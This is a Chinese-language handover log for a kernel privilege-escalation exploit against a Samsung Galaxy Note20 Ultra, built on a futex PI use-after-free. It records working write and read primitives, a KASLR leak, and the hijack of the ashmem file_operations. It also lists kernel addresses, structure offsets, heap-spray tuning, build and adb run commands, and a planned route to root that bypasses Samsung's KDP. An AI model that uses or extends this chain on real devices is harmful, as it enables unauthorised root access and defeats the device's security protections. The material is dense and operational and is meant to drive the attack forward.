# GhostLock Note20U 提权 — 交接文档

> 生成时间：2026-12-13  
> 目标：Samsung Galaxy Note20 Ultra (SM-N9860, c2q, Snapdragon 865, Android 13, kernel 4.19.113-964403, bootloader 锁定) 通过 GhostLock (CVE-2026-43499) 提权到 uid=0。

> ⚠️ **2026-12-13 重大方向修正**：研究了原始 GhostLock（popsicle `slide.c`）、HackTricks 完整链、Mobile Hacking Lab A17 writeup 后确认——**我一直卡在 slide 泄漏，根因是我自己把写原语实现成了 slide 依赖（SIGRETURN painter 画在 .bss 尾），而原始 GhostLock 用 pselect 栈回收（画在内核栈，slide 无关）**。正确路径见 **§10**，建议从 §10 的移植步骤重新推进，不再赌 tracefs。

---

## 1. 一句话现状

**写原语（rb_erase 受限写）已确定性打通，且已升级为多槽位**（consumer 的 `lock_pi(f_chain2)` 加超时 `FUTEX_LOCK_PI+timespec`，ETIMEDOUT 返回 → 可连续多次触发）；**读原语也已打通**（覆盖 `ipv4_table` 里 tcp_mem 项的 `.data` 字段=0xffffff800b2dd358，读 `/proc/sys/net/ipv4/tcp_mem` 实现任意内核读）。KASLR slide 泄漏、fops 劫持、SELinux ashmem 节点都就绪。**唯一卡点**：SKB 堆喷回收的 fake fops 页没落回 base。**已用读原语定位根因**：discard 后 base 的 `page->private(order)=4` —— 丢弃的 order-3 slab **与 buddy 合并成 order-4**（64KB），frag(order-3) 拆块只拿低半段 `base&~0xFFFF`，不落在 base 本身；且 discard/merge 跨 run 非确定。

---

## 2. 环境与工具

| 项          | 值                                                                                                                       |
| ---------- | ----------------------------------------------------------------------------------------------------------------------- |
| 目标机 serial | `REDACTED_SERIAL` (USB)                                                                                                     |
| adb        | `C:\Users\SuperUser\Downloads\S9180-临时Root-便携包\bundle\adb\adb.exe`                                                      |
| NDK        | `C:\Users\SuperUser\Downloads\android-ndk-r28c\android-ndk-r28c`                                                        |
| clang++    | `...\toolchains\llvm\prebuilt\windows-x86_64\bin\aarch64-linux-android35-clang++.cmd`                                   |
| Python     | `C:\Users\SuperUser\.dsh\dsh-runtimes\dsh-primary-runtime\dependencies\python\python.exe`（capstone 在 `note20u\.pylibs`） |
| 工作目录       | `C:\Users\SuperUser\Downloads\kernel_test`                                                                              |
| 内核源码       | `SM-N9860_CHN_13_Opensource\Kernel.tar.gz`（已解压到 `note20u\src\`）                                                         |
| 符号表        | `note20u\out\n986\vmlinux.elf` (58MB) + `symbols.json`                                                                  |
| Aurora 参考机 | `192.168.5.5:44261`（无线，Magisk root；无 RKP/KDP，dmesg/pstore 全被 SELinux 挡，**帮不上**）                                         |

---

## 3. 已打通的资产（务必保持，勿回退）

### 3.1 写原语（rb_erase 受限写）— ✅ 已确定性打通

- 触发链：`futex_lock_pi(f_chain2) → rt_mutex_slowlock → task_blocks_on_rt_mutex → rt_mutex_adjust_prio_chain → rb_erase_cached`。
- **关键坑（曾错 3 轮）**：ARM64 `csel w28,w28,wzr,eq` = **eq 时保留 w28**（= keep-if-eq），源语义是 `if (top_waiter != task_top_pi_waiter(task)) requeue=false`。所以写原语触发要求 **main 必须是 W 的 top waiter**。
- **实现**：owner 线程 `setpriority(PRIO_PROCESS, my_tid(), 19)` 把 O 降到 prio 139；consumer（main）保持 nice=0（prio 120）→ main 成为 top waiter → 写触发。  
  |  |  |  
  | --- | --- |
- 布局（tools.cpp）：layout0 `*(VICTIM)=PAYLOAD` + 寄生 `*(PAYLOAD)=(VICTIM-8)|1`；layout1 `*(VICTIM)=PAYLOAD` + 寄生 `*(PAYLOAD+8)=VICTIM`；layout2 `*(VICTIM)=0`（无寄生）。
- **BOOTID2 验证成功**：boot_id 从 `374b1c6a-...` → `00000000-0000-0000-bcf5-98d228256fba`（layout2 写 0 到 sysctl_bootid）。  
  |  |  |  
  | --- | --- |
- **多槽位（新）**：`prim.cpp consumer()` 的 `lock_pi(&f_chain2)` 改为可超时——`misc.cpp` 新增 `lock_pi_timeout(uaddr, ms)`（`FUTEX_LOCK_PI|FUTEX_PRIVATE_FLAG` + `timespec`，CLOCK_MONOTONIC）。设环境变量 `LOCK_TIMEOUT_MS>0` 时 consumer 返回 `errno=110`(ETIMEDOUT) → `++SLOT` 可达 → 可连续多次写。rb_erase 在阻塞瞬间就触发写，超时只解阻塞、不破坏写。**实测**：BOOTID2 日志出现 `[consumer] lock_pi 返回=-1 errno=110` + `[DBY] consumer returned` + boot_id 前 8 字节=0。
- 写值限制：寄生写要求 PAYLOAD 是可写地址，故**不能写 .text 函数指针**（FOPSTEST 确认寄生写 .rodata 会 fault）；只能写"指向可写内存的指针"。

### 3.2 KASLR slide 泄漏 — ✅（但 flaky）

- 通过 tracefs `sched_blocked_reason`(event 72) `caller` 字段，从 `/sys/kernel/tracing/per_cpu/cpu*/trace_pipe_raw` 原始读。
- 偏移：`worker_thread+0xa0` off 0x5f804，`wakeup_kswapd+0x18` off 0x1d7804。
- **flaky**：同 boot 内重试会失败，必须 fresh reboot。slide 只有虚拟、0x8000 粒度，直映射基址 `0xffffffc000000000`。

### 3.3 SKB 布局 / SKB_DATA_DELTA — ✅ = -3712 (-0xE80)

- `af_unix.c:1880`：`size = min(size, SKB_MAX_HEAD(0) + UNIX_SKB_FRAGS_SZ)` = min(65536, 3712+32768) = **36480**。
- header_len = 3712，frag = 32768 (order-3)。`skb_buf[3712] → 回收页 base`，`skb_buf[0x1000] → base+0x180`。
- `__alloc_skb` 反汇编 `sub w25,w21,#0x180`（0x180=384=SKB_DATA_ALIGN(sizeof(skb_shared_info))）。
- **注意**：k40 PoC 用的是 `-0x1000`（它自己的布局），**Note20U 必须用 -3712**。

### 3.4 fops 劫持（ashmem_misc.fops）— ✅ 不 panic（避开 misc_list）

- 单指针写：`*(ashmem_misc.fops) = fake_fops`（不再是 misc_list 插假节点——那会 panic）。
- open /dev/ashmem 走**未改动的 misc_list**，找到真 ashmem 后用被劫持的 fops。
- **SELinux**：`/dev/ashmem` 是 `u:object_r:ashmem_device:s0`，shell 打不开；要开 `/dev/ashmemcff73f41-...`（`ashmem_libcutils_device`，动态扫描 `/dev/ashmem*` 找可开节点）。

---

## 4. 关键地址（const.h，已从 vmlinux.elf 复核）

```
LINK_ASHMEM_MISC        = 0xffffff800ad65118
LINK_ASHMEM_MISC_FOPS   = 0xffffff800ad65128  (asmhem_misc + 0x10)
LINK_ASHMEM_FOPS        = 0xffffff8009b6c300
LINK_CONFIGFS_READ      = 0xffffff8008396054  (configfs_read_file)
LINK_CONFIGFS_WRITE     = 0xffffff8008396554  (configfs_write_bin_file)
LINK_GENERIC_SPLICE     = 0xffffff800831fa64
LINK_NOOP_LLSEEK        = 0xffffff80082da43c
LINK_ASHMEM_IOCTL       = 0xffffff8008f566d4
LINK_ASHMEM_MMAP        = 0xffffff8008f56fbc
LINK_ASHMEM_OPEN        = 0xffffff8008f5713c
LINK_ASHMEM_RELEASE     = 0xffffff8008f571c4
LINK_ASHMEM_SHOW_FDINFO = 0xffffff8008f572c4
sysctl_bootid           = 0xffffff800b4e4cec
```

- ASHMEM_SET_NAME = `0x41007701`（Samsung `ASHMEM_NAME_LEN=256`）。
- **ASHMEM_NAME_PREFIX_LEN = 12**（`"dev/ashmem/"`），configfs_buffer 覆写在 name 上要减 12。
- configfs_buffer 偏移：page=16, needs_read_fill=64, bin_buffer=72, bin_buffer_size=80, cb_max_size=84。
- file_operations 偏移：owner=0, llseek=8, read=16, write=24, ioctl=72, mmap=88, open=104, release=120, splice_read=192。

---

## 5. 源码结构与关键文件

```
note20u\dby-n9860\
  prim\prim.cpp        # 写原语：owner setpriority(+19)，consumer 无 setpriority
  spray.cpp            # SKB 堆喷：SKB_DATA_DELTA=-3712，k40 式 prepare/pre/post ctx + pin_to_core0
  carrier.cpp          # fops 劫持：ashmem_misc.fops + configfs ARW；env 诊断开关
  const.h              # 所有地址/偏移
  main.cpp             # 模式：BOOTID2 / CARRIER / SPRAY_ONLY / NOCHILD
  tools.cpp, init_addrs.cpp, kslide.cpp, signal\*.cpp
note20u\src\           # 解压的内核源码（mm/slub.c, net/unix/af_unix.c, net/core/skbuff.c,
                       #   drivers/staging/android/ashmem.c, include/linux/fs.h, ...）
note20u\out\           # 分析脚本 + vmlinux.elf + symbols.json
ghostlock-k40-419\     # k40 PoC 参考（fops.c/util.c/pipe.c/targets/note20u-n9860/target.h）
```

### 诊断 env 开关（carrier.cpp）

- `FOPSTEST=1`：劫持到真实 ashmem_fops（.rodata）→ 寄生写写 .rodata → 在写原语阶段 panic（证明写原语寄生写确实落在 PAYLOAD+8）。
- `NOOPEN=1`：假 fops 的 open=NULL → 若仍 panic 则崩在 `fops_get`（读 owner）→ **已确认回收失败**。

---

## 6. 构建与运行

### 构建（在 `note20u\dby-n9860`）

```powershell
& "C:\...\aarch64-linux-android35-clang++.cmd" -static -O2 -std=c++20 -pthread -I. -include compat.h main.cpp init_addrs.cpp tools.cpp carrier.cpp spray.cpp prim/prim.cpp prim/misc.cpp signal/setup_sig.cpp signal/sig_handler.cpp kslide.cpp -o dby_dmap
```

### 运行（每 boot 一次写原语）

```powershell
adb reboot
# 等 sys.boot_completed=1 且 uptime>120（slide 泄漏需要 fresh boot）
adb push dby_dmap /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/dby_dmap
adb shell "cd /data/local/tmp; SKIP_ADDR_GUARD=1 CARRIER=1 nohup ./dby_dmap >c2.log 2>&1 </dev/null &"
# 看日志：adb shell cat /data/local/tmp/c2.log
```

模式：`BOOTID2=1`(写原语验证) / `CARRIER=1`(fops 劫持) / `SPRAY_ONLY=1`(只堆喷，用于查 slabinfo) / `NOCHILD=1`(跳过 fork)。

---

## 7. 当前卡点：SKB 回收（fake fops 没落回 base）

### 症状

`CARRIER` 日志停在 `[carrier] selfcheck begin`（无 `open ashmem fd=`）→ panic。fsync 已保证日志落盘。

### 已确认的定位链

1. panic 在 `open("/dev/ashmemXXX")` 的 `misc_open`。
2. `NOOPEN=1`（open=NULL，本应成功）仍 panic → 崩在 `fops_get→try_module_get(fake_fops->owner)`。
3. `fake_fops->owner` 是垃圾指针（不是 0）→ **fake fops 不在 base+0x180** → 回收失败。

### 根因（源码级，mm/slub.c 实测）

- `CONFIG_SLUB_CPU_PARTIAL=y`，`MIN_PARTIAL=5`，mm_struct(size=1024) 的 `cpu_partial=6`。
- 空 slab 要 `n->nr_partial >= s->min_partial(=5)`（**节点** partial 列表 ≥5）才 `discard_slab` 回 buddy（`__slab_free` 3164 行；若 slab 在 per-CPU 列表 `!n` 则 3145 行提前 return，不 discard）。
- k40 原版打洞（pre 31 + post 31 + spray 每 slab 关 1 个）只产生 **2 个**节点 partial slab <5 → leak slab 不 discard。
- 改全关 memfd 后 slabinfo 显示打洞后 **3 个 slab 被 discard**（51 vs 预期 54），但 CARRIER 仍 panic → 即便 discard 了，frag 也可能因 **buddy 合并 / migratetype / free_area[3] 顺序**没拿到 leak child 的 slab。

### 根因（读原语实测，2026-12-13 新）

用读原语读 base 的 `struct page`（vmemmap `0xffffffbf00000000 + pfn*0x40`，`STRUCT_PAGE_SIZE=0x40`）：

- **discard 后（SKIP_RECLAIM=1，未 reclaim）**：`page->private(order)=4` → 丢弃的 order-3 slab **与 buddy 合并成 order-4（64KB）块**。所以 frag(order-3) 的 `alloc_pages` 从 `free_area[3]` 取不到 base（base 已进 `free_area[4]`），只能拆 order-4 块拿**低半段 `base & ~0xFFFF`**。
- **合并/丢弃跨 run 非确定**：另一次 run 读到的 `private=0x200000`（不是 order），说明 discard 时有时无、合并阶数也变。
- `struct page` 布局：offset0=flags（PG_slab/PG_head/PG_buddy 之类原子标志）、offset8/16=lru.next/lru.prev、offset24=mapping、offset32=index、offset40=private(空闲页存 order)/slab 存 counters。**PG_buddy=0x80 在 private 字段（不在 flags）**，所以看 flags 判断不了 free 状态。
- 直映射 `P0_PAGE_OFFSET=0xffffffc000000000`、`VMEMMAP_START=0xffffffbf00000000`（target.h 已核）。

### 已试过但无效

1. `hole_cnt=192`；2. `pin_to_core(0)`；3. k40 全套 prepare(32slab)/pre/post ctx；4. 全关 post+spray memfd；5. 去掉 skb_shape（整形页抢链头）；6. 减少 close/reclaim 间 sched_yield；7. 移除 POST-CLOSE slabinfo 诊断（竞态窗口）。均未解决——因根因是 **buddy 合并 + 跨 run 非确定**。

### slabinfo 观测（`/proc/slabinfo`，grep `^mm_struct`）

- 空闲态：`448 448 1024 32 8 : ... 14 14 0`（14 slab）。
- 打洞后（1/slab 关闭）：`1652 1664 ... 52 52 0`（2 slab discard）。
- 打洞后（全关）：`1495 1632 ... 51 51 0`（3 slab discard，137 free 对象）。

### 已试过但无效

1. `hole_cnt=192`；2. `pin_to_core(0)`；3. k40 全套 prepare(32slab)/pre/post ctx；4. 全关 post+spray memfd。均未解决。

---

## 8. 下一步（读原语已打通，主攻回收落位）

### 新增资产

- **读原语**：`prim.cpp` 的 `read_link(addr,data,n,layout)` 覆盖 `LINK_TCPMEM_DATA=0xffffff800b2dd358`（`ipv4_table` 里 tcp_mem 项的 `.data` 字段，从 `.rela.dyn` 重定位确认）后读 `/proc/sys/net/ipv4/tcp_mem`；`read_link_direct` 读直映射（target 不加 slide）。`READTEST=1` 实测读 sysctl_tcp_mem 得 `0x1ed68/0x3dad0`=126312/252624 ✓。注意 layout1 寄生写会覆盖 target+8（data[1] 是垃圾），data[0]/[2] 有效。
- **诊断模式**：`FRAGTEST=1`（spray 后读 fake_fops 位置 + base 的 page 字段）、`SKIP_RECLAIM=1`（只 discard 不 reclaim）、`SCANTEST=1`（扫 base±31*0x8000 找 fake_fops 签名）、`LOCK_TIMEOUT_MS=N`（多槽位超时）。


### 路线 1：处理 buddy 合并（order-4）

- 丢弃的 order-3 slab 与 buddy 合并成 order-4；frag(order-3) 只拿到低半段 `base & ~0xFFFF`。
- **已实现动态检测**：`spray.cpp` 加 `g_read_u64` 回调（main.cpp 注入读原语），discard 后读 `base` 的 `page->private(order)=N`（vmemmap `0xffffffbf00000000 + pfn*0x40 + 0x28`），算 `frag = base & ~((2^N*4096)-1)` 再重算 payload_base。spray 从 6 slab 加到 **16 slab**（discard 更稳定）。
- **实测**：N=3（无合并）或 N=4（合并）都能读到并算出 frag，但 **frag 仍没落 base**（owner 垃圾）→ 根因不是 merge，而是 **free_area[3] 里还有 stale 页，frag 的 order-3 分配取到链头 stale 页而非 base**。

### 路线 2（推荐，最省）：多槽位直写 fake fops 到已知可写地址

- 写原语已多槽位（`LOCK_TIMEOUT_MS`）。但**写值受限**：寄生写要求 PAYLOAD 可写，不能写 .text 函数指针（写 .rodata 会 fault）。所以"直写函数指针"仍不成立——仍需先有可写页放函数指针。
- 结合读原语：可用读原语在堆喷后**扫出 fake_fops 实际落点**（签名 owner=0 + read=`LINK_CONFIGFS_READ+slide`），再用该地址做 fops 劫持，彻底绕开"必须落在 base"的假设。

### 路线 3：换更小 order 的可回收对象

- 若不想跟 order-4 合并缠斗，可换用**会回 order-0/order-1 的缓存**（如 pipe_buffer、shmem、seq_file）做泄露+回收，避开高阶 buddy 合并。代价：要重新调 KernelSnitch 泄露目标。

### 路线 4：SKB 链定位 frag 真址（确定性，卡在拿 current）

- frag 页地址确定性记录在 socket 的 skb：`sk_receive_queue → skb → skb_shared_info.frags[0].bv_page`。
- 链起点需要 `current` 的 task_struct。arm64 的 `current` 在 **`sp_el0` 寄存器**（`mrs %0, sp_el0`，arch/arm64/include/asm/current.h:19），读不到。
- per-cpu 变量 `__entry_task`（`0xffffff800a706070`，`.kernel` 段）在入口/上下文切换时同步维护 == current；运行时地址 = `__entry_task + __per_cpu_offset[cpu]`。
- **卡点**：读 `__per_cpu_offset[cpu]`（`0xffffff800ac1ee58`，`.kernel2` 段）会 **panic**（读原语 layout1 寄生写写 target+8 时，`__per_cpu_offset` 区域疑似运行时只读）。CURRETEST=1 两连 panic、c.log 都没生成；BOOTID2 同二进制正常 → 确认是读该地址本身崩。
- **符号**：`__per_cpu_start=0xffffff800a706000`、`__per_cpu_offset=0xffffff800ac1ee58`、`init_task=0xffffff800ac2f9c0`、`__entry_task=0xffffff800a706070`。

---

## 9. 重要经验 / 防回退清单

1. **csel 语义**：`csel w28,w28,wzr,eq` 是 keep-if-eq。main 必须是 top waiter（O 降优先级 +19，main 保持 nice 0）。
2. **SKB_DATA_DELTA=-3712**（不是 k40 的 -0x1000）。
3. **ashmem 有 12 字节前缀** `"dev/ashmem/"`，configfs_buffer 字段要减 12；ASHMEM_SET_NAME=0x41007701（256 字节）。
4. **SELinux**：开 `/dev/ashmem` 会被拒（ashmem_device），要开 `/dev/ashmem<uuid>`（ashmem_libcutils_device）。
5. slide 泄漏 flaky，需 fresh reboot；写原语设 `LOCK_TIMEOUT_MS>0` 后多槽位（每次消费返回 ETIMEDOUT），默认不设则单槽阻塞。
6. panic 日志全被 SELinux 挡（dmesg/pstore/last_kmsg/dev/kmsg），tracefs 事件 enable/format 也挡（只有 trace_pipe 文本可读），所以定位靠 **fsync 日志 + NOOPEN/FOPSTEST 二分 + slabinfo**。
7. RKP/KDP 只保护 cred/ns/页表/rodata（查过 kdp.h/rkp.h），**不拦 fops 劫持**；CFI/DEBUG_RT_MUTEXES/FUNCTION_TRACER 均未开。

---

## 10. 研究结论与正确路径（2026-12-13 新，替代 §7/§8 的旧路线）

> 这一节是**方向性修正**：之前的路线（SIGRETURN painter 写原语 + SKB 堆喷 + tracefs slide 泄漏）方向本身错了，导致反复撞 slide 泄漏 flaky。正确做法是移植原始 GhostLock 的 **pselect 栈回收写原语（slide 独立）**，配合 **boot_id 三锚点 slide 泄漏**、**init_task 链表走定位对象**、**pipe_buffer 物理 R/W + workqueue 终局**。

### 10.1 研究来源（务必先读）

- **HackTricks 完整链**：<https://hacktricks.wiki/en/binary-exploitation/linux-kernel-exploitation/futex-pi-uaf-pipe-buffer-workqueue-usermodehelper.html> —— 抽象的原始链 + runtime discovery + pipe 清理。
- **popsicle slide.c（原始 GhostLock KASLR 泄漏代码）**：<https://github.com/x-spy/CVE-2026-43499-popsicle/blob/main/source/src/slide.c> —— pselect 栈回收 + boot_id 泄漏的完整实现。
- **Mobile Hacking Lab A17 writeup**：<https://www.mobilehackinglab.com/blog/cve-2026-43499-ghostlock-a17-root-shell> + 仓库 <https://github.com/mobilehackinglab/ghostlock-a17> —— Samsung KDP 绕过（workqueue 终局）。
- **Bugel m3q/AZF1 park**：<https://github.com/Bugel/cve-2026-43499-m3q-azf1> —— 确认 Root-My-Galaxy 的 tracefs 是「Samsung 适配」，替代了 popsicle 的 P0 boot_id slide。

### 10.2 根因：我的写原语是 slide 依赖的，原始是 slide 独立的

|                 | 我的实现（旧，错）                                                 | 原始 GhostLock（对）                          |
| --------------- | --------------------------------------------------------- | ---------------------------------------- |
| 假 rt_mutex 树画在哪 | SIGRETURN painter → 内核 **.bss 尾** `LINK_LOCK_START+slide` | pselect 栈回收 → **内核栈**（直接映射地址，跟 slide 无关） |
| 写原语 LOCK        | `LINK_LOCK_START + slide`（slide 依赖）                       | 内核栈地址（slide 无关）                          |
| 结果              | 必须先拿 slide 才能写                                            | 写原语天生 slide 独立，可先写 boot_id 再反推 slide     |

**结论**：我之所以反复赌 tracefs slide 泄漏，是因为写原语设计成了 slide 依赖。换成 pselect 栈回收后，slide 泄漏的 flaky 问题**整个消失**（用 boot_id 直映射泄漏即可）。

### 10.3 正确链（HackTricks / popsicle / A17 汇总）

```
futex PI 竞态 → 悬空 waiter 状态
  → pselect 栈回收 → 假 rt_mutex_waiter（画在内核栈，slide 无关）
  → rb_erase → 受限对齐指针写（slide 独立，可写任意可写地址）
  → boot_id ctl_table 三锚点(procname/data/proc_handler)交叉验证 → KASLR slide
  → init_task.tasks 链表反向走 → 找自己 task_struct → files → fdt → fdtable → file
  → 伪造 pipe_buffer.page → 任意物理 R/W
  → 伪造 work_struct → call_usermodehelper_exec_work → uid=0（避开被 KDP 静默丢弃的 cred 补丁）
```

### 10.4 KDP 关键结论

- **KDP_DMAP 只保护 SLAB 页直映射**（`mm/slub.c` 的 `dmap_prot(page_to_phys, order, 1/0)`，allocate 时 protect、free 时 unprotect）。**不保护内核镜像 .data 的直映射**。
- **KDP/RKP 会静默丢弃**对受保护数据（cred、task-slab、SELinux 状态）的写入（A17 明确证实）。→ 我之前 PAD 写 boot_id 无变化，很可能是这类静默丢弃（或 phys_load 错），**不是**「phys_load 一定错」。
- 终局**不要写 cred**，走 workqueue usermodehelper（用 init 的既有特权，不改受保护的 cred）。

### 10.5 移植步骤（具体，按序）

> ⚠️ 见 §10.8.1：popsicle 的 sched_setattr 触发 + pi_tree_entry 布局在本机**不可用**（调度器 PI 被三星掏空）。本机用 lock_pi block 触发 + **tree_entry 布局**（已能跑通写原语）。移植时只参考 popsicle 的「假 waiter 画 SKB 回收页 + boot_id 泄漏」思路，触发/布局用本机已验证的 lock_pi + tree_entry。

1. **移植 pselect 栈回收写原语**（把 `slide.c` 的 pselect 部分对齐到 Note20U 4.19）：
   - 假 waiter 字段布局（popsicle `prepare_slide_pselect_fdsets`）：`tree_pc`、`tree_right`、`tree_left`、`tree_prio`、`pi_parent`、`pi_right`、`pi_left`、`pi_prio`、`task`、`lock`、`wake_state`。
   - 触发：waiter 线程 `FUTEX_LOCK_PI(f_pi_chain)` + `FUTEX_WAIT_REQUEUE_PI(f_wait → f_pi_target)`；owner 线程 `FUTEX_LOCK_PI(f_pi_target)`；main `FUTEX_CMP_REQUEUE_PI`；consumer 线程 `sched_setattr`（`(calls%19)+1`）触发 rb_erase。
   - **需对齐 Note20U 4.19 的偏移**：`struct rt_mutex_waiter`（`tree_entry`/`pi_tree_entry`/`task`/`prio` 偏移，从源码 `include/linux/rtmutex.h` + vmlinux.elf 对齐）；`PSELECT_WAITER_WORD_SHIFT`/`PSELECT_NFDS`（栈帧深度）。
2. **boot_id slide 泄漏**（`slide_read_stext`）：写原语把 boot_id 的 `ctl_table.data` 重指到已知符号（如 `nfulnl_logger` 之类 .text/.data 符号），读 `/proc/sys/kernel/random/boot_id` 泄漏 slid 指针 → `stext = leaked - 符号offset`。三锚点（procname/data/proc_handler）交叉验证。
   - 已知符号：`sysctl_bootid=0xffffff800b4e4cec`、`init_task=0xffffff800ac2f9c0`、`worker_thread` off 0x5f764、`schedule` off 0x1908994（从 symbols.json 查更多）。
3. **init_task 链表走定位 task_struct**（替代 flaky 的 KernelSnitch find_collisions）：
   - `init_task.tasks.prev` 反向走（`container_of(prev, task_struct, tasks)`），直到 `tgid == getpid()`。
   - 然后 `task.files → files_struct.fdt → fdtable.fd` 找自己的 ashmem/configfs 文件描述符。
   - **需对齐**：`task_struct.tasks`/`tgid`/`files` 偏移、`files_struct.fdt`、`fdtable.fd`（源码 `include/linux/sched.h`/`include/linux/fdtable.h`）。
4. **pipe_buffer 物理 R/W**（popsicle `pipe.c` / A17）：伪造 `pipe_buffer.page` → 物理读写。
5. **workqueue 终局**（A17）：伪造 `work_struct` → `call_usermodehelper_exec_work`，用 `ptmx` 分配风暴唤醒 worker。

### 10.6 需要重对齐的偏移清单（Note20U 4.19.113）

- `rt_mutex_waiter`：`tree_entry`(0x0?)/`pi_tree_entry`/`task`/`prio`/`deadline`（`include/linux/rtmutex.h`）。
- `task_struct`：`tasks`/`tgid`/`pid`/`files`/`cred`（`include/linux/sched.h`）。
- `files_struct`/`fdtable`/`file`：`fdt`/`fd`/`private_data`/`f_op`（`include/linux/fdtable.h`/`fs.h`）。
- `pipe_inode_info`/`pipe_buffer`：`pipe_bufs`/`page`/`ops`（`include/linux/pipe_fs_i.h`）。
- 全部从 `note20u\src\` 源码 + `note20u\out\n986\vmlinux.elf` + `symbols.json` 对齐（A17 用 kallsyms+BTF 审计，我们没有 BTF，用源码+符号表）。

### 10.7 参考实现文件（移植时对照）

- popsicle：`source/src/slide.c`（pselect+boot_id）、`fops.c`、`pipe.c`、`preload.c`、`kernelsnitch/`、`generate_target.py`（提取 P0/物理加载地址）。
- A17：`src/`（KDP 兼容终局 + workqueue）、`docs/OFFSETS.md`、`docs/PORTING.md`。

### 10.8 未决问题（2026-12-13 二次修正）

- ❌ **之前「phys_load=0xa0260000、直映射被 KDP 拦」的结论是错的**。读了 A17 的 `target.h`/`pipe_physrw.c` 后纠正：
  - A17（MediaTek）布局：`KIMAGE_TEXT_BASE=0xffffffc080000000`、`P0_KERNEL_PHYS_LOAD=0x40000000`(=P0_PHYS_OFFSET=DDR基址)、`DIRECT_MAP_BASE=0xffffff8000000000`——和 Note20U（`LINK_TEXT=0xffffff8008080000`、DDR `0x80000000`、直映射 `0xffffffc000000000`）完全不同。
  - **三星直映射读写都通**：A17 的 configfs ARW 直接读/写直映射地址（pipe_buffer 在 kmalloc-2k slab，靠扫描定位并伪造 page 字段）。所以 **KDP 不拦直映射**，我之前 PAD 写 boot_id 无变化 = **phys_load 用错了**（0xa0260000 是 aurora 参考机的，aurora 的 kernel_size=0x030c080c 与本机 0x032c400c 不同，很可能不是同款 c2q）。
- ⚠️ **本机 phys_load 仍未知**。Snapdragon 865 候选：`0x80080000`（标准 ARM64 Image 加载）或 `0x80000000`。BRUTE_PAD 试过 0x80000000 panic（LOCK 落在 68MB 保留区），说明内核加载在 ~0xa0000000+。**下一步**：用 pselect 写原语（slide 独立）做 boot_id 泄漏时，`p0_alias` 用的 P0 需要重新从本机 boot.img 提取（generate_target.py 的 xbl_config 逻辑，或直接读 DTB reserved-memory 的「Kernel code」区）。


### 10.8.1 phys_load 三次修正（2026-12-13 晚，实测确定性结论）

**结论（已验证，不再重复撞）**：

- ❌ **phys_load ≠ 0xa0260000**：读原语（tree_entry 布局 + slide 泄漏）读直映射别名 `sysctl_bootid`（`0xffffff800b4e4cec + PAD_OFFSET(0xa0260000)` = `0xffffffc0236c4cec`）得到 **0**，而 boot_id 是 UUID 字符串 → 别名映射到错误物理页。**aurora 参考机 ≠ 本机**（kernel_size 差 2MB），其 0xa0260000 不能套用。
- ❌ **phys_load ≠ 0x80080000**：BRUTE_PAD 写 0x80080000 时 LOCK 落物理 70MB（保留区）→ panic（同样 0x80000000 落 68MB panic）。
- ✅ **内核数据（非零）从物理 0xa4664cec 开始**（PADREAD 扫 0xa0000000..0xa4000000 @2MB：0xa0000000..0xa1000000 全 0，0xa1200000 起变非零）。0xa4664cec 是第一个非零物理地址 = 内核 .text/.data 起点，所以 **\_text（phys_load）≈ 0xa4600000**（0xa4464cec~0xa4664cec 之间唯一的 2MB 对齐值），sysctl_bootid ≈ 0xa4600000+0x3464cec = **0xa7a64cec**（在扫描范围 0xa7464cec 之外，所以没扫到 UUID）。⚠️ 之前「phys_load≈0xa1200000」是错的（误把别名物理地址减 offset）。

**直映射结论（纠正 §10.4）**：

- **直映射读是通的**（读原语成功读回别名处内容，没被 KDP 拦）。之前 BOOTID2 写 boot_id 无变化 = **写到了错误物理页**（phys_load 错），**不是 KDP 静默丢弃**。

**写原语布局关键教训（重要，避免重蹈）**：

- **tree_entry 布局才是本机正确布局**（我的 lock_pi block 触发路径）。layout0/1/2 用 tree_entry（`parent_color/right/left`），写方向正确（`*(VICTIM)=PAYLOAD`）。
- **pi_tree_entry 布局（popsicle put_direct_waiter 的移植）写方向是错的**：我把 layout 改成 `{1,0,0, VICTIM-0x10, 0, PAYLOAD, ...}` 后，读原语读别名得到 `0x1ed68`（=sysctl_tcp_mem[0]，说明 .data 没被重指向）——因为 rb_erase 写 rb_left(+0x10) 还是 rb_right(+0x8) 取决于 `parent->rb_left==old` 条件，本机 .data 字段内容不等于 fake waiter 地址，写偏了。**已回退 tree_entry**。
- 结论：**popsicle 的 pi_tree_entry 布局是配合 sched_setattr 触发路径的；本机 sched_setattr 的调度器 PI 传播被三星掏空（空 JOPP 链表），所以只能用 lock_pi block 触发 + tree_entry 布局**。硬搬 pi_tree_entry 会破坏写原语。

**确定 phys_load 的正确方法**（已实现 PADREAD 模式）：

- 读原语（tree_entry + slide）逐个候选读 `sysctl_bootid` 的直映射别名，**内容 == boot_id 前 4 字节（proc_dointvec 只读 4 字节 int！）** 的候选就是 phys_load。读比写安全（不 panic）。
- 注意：读原语走 tcp_mem 的 proc_dointvec，**只回 4 字节 int**（data[0] 是别名前 4 字节零扩展），比较必须用 boot_id 前 4 字符（如 `0x39356238`="95b8"），不是 8 字节。
- 阻塞点：**slide 泄漏 flaky**（tracefs sched_blocked_reason 投票，worker_thread/kswapd caller 事件 ~50% 凑不到，连续 4+ 次失败出现过）。usleep 已 200ms→1000ms。
- 若继续扫：扫 0xa1200000 附近（`_text` 可能 0xa1280000，即 phys_load=0xa1200000 但 P0_KERNEL_PHYS_LOAD=\_text 地址），并复核 sysctl_bootid offset。

### 10.8.2 本机物理内存布局（从 boot.img DTB 解析，2026-12-13 定稿）

**来源**：`boot_1793434111204.img`（hdr_ver=2），DTB 在 `kernel@0x1000` + `ramdisk@0x32c6000` 之后的 `0x3377000`，dtb_size=0x181cf3。用 `note20u\parse_dtb.py` 解析（已能正确提取+walk reserved-memory）。

**boot header**：`kernel_size=0x32c400c`、`kernel_addr=0x8000`（TEXT_OFFSET，非完整物理地址）、`ramdisk_addr=0x2000000`、`tags_addr=0x1e00000`、`dtb_addr=0x1f00000`、`page=0x1000`、`hdr_ver=2`。

**reserved-memory（`/reserved-memory/`）**：

- hyp_region 0x80000000–0x80600000 (6MB)
- xbl_aop 0x80603000–0x80860000；reserved@80860000 (0x20000)；smem 0x80900000–0x80b00000 (2MB)
- **removed_region 0x80b00000–0x86000000 (83MB)** ← 0x80000000/0x80080000 的 LOCK 落 68/70MB 都在这，所以 panic
- pil\_* 固件 0x86200000–0x90500000（camera/wlan/ipa/gpu/npu/video/cvp/cdsp/slpi/adsp/spss/secure_heap 等，no-map）
